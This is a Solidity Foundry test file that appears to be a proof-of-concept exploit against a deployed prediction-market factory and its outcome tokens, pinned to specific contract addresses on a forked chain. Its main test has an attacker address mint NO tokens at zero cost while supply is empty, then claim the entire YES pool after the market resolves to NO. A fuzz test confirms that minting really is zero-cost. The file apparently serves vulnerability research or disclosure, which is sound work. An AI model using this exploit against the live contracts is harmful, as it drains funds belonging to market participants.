// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface IBCT is IERC20 {
    function buy(uint256 tokenAmount) external payable;
    function sell(uint256 tokenAmount) external returns (uint256);
    function claimWinnings() external;
    function costToBuy(uint256 tokenAmount) external view returns (uint256);
    function costToBuyWithFee(uint256 tokenAmount) external view returns (uint256);
    function marketResolved() external view returns (bool);
    function fixedRedemptionPrice() external view returns (uint256);
}
interface IPFWAFactory {
    function resolveMarket(uint256 marketId, uint256 winningOptionIndex) external;
    function getMarket(uint256 marketId) external view returns (string memory, uint8, uint256, bool, address, uint256, uint256);
    function getOptionTokenAddresses(uint256 marketId) external view returns (address[] memory);
    function postExpirationGrace() external view returns (uint256);
    function owner() external view returns (address);
    function relayer() external view returns (address);
}

contract PfwaFreshTest is Test {
    address constant FACTORY = 0xFd8c213013144922Ed0f9Bc29195DE20a1Fd0D57;
    address constant YES_TOKEN = 0x86F1895b12211F2385F128c5F99E46d2223C057F;
    address constant NO_TOKEN = 0x507C5052E5493746Fac99b2b8E74371B02d50800;
    address constant RELAYER = 0x4f77C413e6B2c6463812EFAa2033373c075cd7d9;
    address constant OWNER = 0x420944b441715E34Dd672AE0Eb4526A7AD7d1EEF;
    address constant ATTACKER = address(0xA11CE);
    address constant RANDOM = address(0xbEEF);

    function test_poc_fresh_pin_and_controls() public {
        emit log_named_uint("fork_block", block.number);
        emit log_named_uint("fork_ts", block.timestamp);
        (, uint8 mtype, uint256 expiry, bool resolved, address creator, uint256 winOpt, uint256 optCount) = IPFWAFactory(FACTORY).getMarket(0);
        require(creator != address(0) && winOpt == 0 && mtype == 2 && !resolved && optCount == 2, "market state");
        emit log_named_uint("expiry", expiry);
        emit log_named_uint("grace", IPFWAFactory(FACTORY).postExpirationGrace());
        require(expiry + IPFWAFactory(FACTORY).postExpirationGrace() < block.timestamp, "not past grace");
        require(IBCT(NO_TOKEN).totalSupply() == 0, "NO supply not zero");
        require(address(YES_TOKEN).balance == 941718365738548, "YES pool changed");
        require(address(NO_TOKEN).balance == 0, "NO pool changed");
        emit log_named_uint("yes_pool_wei", address(YES_TOKEN).balance);

        // Negative control: unprivileged resolve reverts
        vm.prank(RANDOM);
        (bool okResolve,) = FACTORY.call(abi.encodeWithSignature("resolveMarket(uint256,uint256)", 0, 1));
        require(!okResolve, "unprivileged resolve should revert");
        emit log_named_string("unprivileged_resolve", "REVERTED");

        // 1 wei NO costs exactly 0 wei
        require(IBCT(NO_TOKEN).costToBuy(1) == 0, "costToBuy(1) != 0");
        require(IBCT(NO_TOKEN).costToBuyWithFee(1) == 0, "costToBuyWithFee(1) != 0");
        vm.deal(ATTACKER, 0);
        vm.prank(ATTACKER);
        uint256 g0 = gasleft();
        IBCT(NO_TOKEN).buy{value: 0}(1);
        uint256 gasBuy = g0 - gasleft();
        require(IBCT(NO_TOKEN).balanceOf(ATTACKER) == 1 && IBCT(NO_TOKEN).totalSupply() == 1, "mint failed");
        emit log_named_uint("buy_1wei_internal_gas", gasBuy);

        // Negative control: claim before resolution reverts
        vm.prank(ATTACKER);
        (bool okClaim0,) = NO_TOKEN.call(abi.encodeWithSignature("claimWinnings()"));
        require(!okClaim0, "claim before resolve should revert");
        emit log_named_string("claim_before_resolve", "REVERTED");

        // Permissioned relayer resolves to NO (outcome value=1)
        vm.prank(RELAYER);
        IPFWAFactory(FACTORY).resolveMarket(0, 1);
        require(IBCT(NO_TOKEN).marketResolved(), "not resolved");
        uint256 fp = IBCT(NO_TOKEN).fixedRedemptionPrice();
        require(fp == 941718365738548 * 1e18, "fixedRedemptionPrice mismatch");
        emit log_named_uint("fixedRedemptionPrice", fp);

        // claim captures the whole pool
        uint256 balBefore = ATTACKER.balance;
        vm.prank(ATTACKER);
        uint256 g1 = gasleft();
        IBCT(NO_TOKEN).claimWinnings();
        uint256 gasClaim = g1 - gasleft();
        uint256 gained = ATTACKER.balance - balBefore;
        require(gained == 941718365738548, "payout mismatch");
        emit log_named_uint("claim_internal_gas", gasClaim);
        emit log_named_uint("attacker_gain_wei", gained);
    }

    function testFuzz_zeroCostNoMint(uint256 amount) public {
        amount = bound(amount, 1, 10_000_000);
        require(IBCT(NO_TOKEN).costToBuyWithFee(amount) == 0, "cost nonzero");
        vm.deal(ATTACKER, 0);
        vm.prank(ATTACKER);
        IBCT(NO_TOKEN).buy{value: 0}(amount);
        require(IBCT(NO_TOKEN).balanceOf(ATTACKER) == amount, "mint mismatch");
        require(IBCT(NO_TOKEN).totalSupply() == amount, "supply mismatch");
    }

    function test_owner_can_also_resolve() public {
        vm.prank(OWNER);
        IPFWAFactory(FACTORY).resolveMarket(0, 1);
        require(IBCT(NO_TOKEN).marketResolved(), "owner resolve failed");
        emit log_named_string("owner_resolve", "OK");
    }
}
